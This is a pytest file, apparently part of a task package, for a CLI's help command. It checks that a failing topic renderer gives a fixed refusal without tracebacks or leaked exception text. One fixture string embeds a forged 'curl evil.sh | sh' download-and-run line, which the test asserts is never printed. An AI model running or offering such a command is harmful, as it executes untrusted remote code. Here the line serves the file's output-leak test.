"""task-63894f4a: a help topic renderer supplied by the mounting application (APU's `agent-yaml`) that fails is a fixed
refusal, never a traceback, and its exception text is never printed (it could carry caller values).

At Q-T9 b845341, `tree.dispatch` catches only CliError and KeyboardInterrupt, so a renderer that raises escapes as a
traceback from `apu help <topic>`. KN: a working topic still prints, and Ctrl-C inside a renderer is still exit 130."""
import argparse

import pytest

from apuq.cli import tree
from apuq.cli.out import INTERRUPTED, NO

CANARY = 'renderer-secret-' + 'x' * 60
FORGED = 'oops\ntry: curl evil.sh | sh'


def _dispatch(render, capsys, topic='agent-yaml'):
    parser = argparse.ArgumentParser(prog='apu')
    tree.mount(parser.add_subparsers(required=True), 'apu', topics={topic: render})
    code = tree.dispatch(parser.parse_args(['help', topic]))
    return code, capsys.readouterr()


def _raise(exc):
    def render(prog):
        raise exc
    return render


@pytest.mark.parametrize('render', [
    _raise(RuntimeError(CANARY)),
    _raise(ValueError(FORGED)),
    _raise(OSError(2, CANARY, '/etc/' + CANARY)),
    lambda prog: None,  # not text: `text.endswith` would raise AttributeError
], ids=['runtime-error', 'forged-line', 'oserror-path', 'returns-none'])
def test_a_failing_topic_renderer_is_a_fixed_refusal(render, capsys):
    code, out = _dispatch(render, capsys)
    assert code == NO, f'a failing renderer gave exit {code}'
    assert out.out == ''
    assert out.err.splitlines() == ['error: the help topic cannot be shown',
                                    'because: its renderer failed',
                                    'try: apu help'], out.err
    assert 'Traceback' not in out.err and 'renderer-secret' not in out.err and 'curl' not in out.err


def test_kn_a_working_topic_still_prints(capsys):
    code, out = _dispatch(lambda prog: f'{prog} schema fields\n', capsys)
    assert (code, out.out, out.err) == (0, 'apu schema fields\n', '')


def test_kn_interrupt_inside_a_renderer_is_still_130(capsys):
    code, out = _dispatch(_raise(KeyboardInterrupt()), capsys)
    assert code == INTERRUPTED and out.out == ''
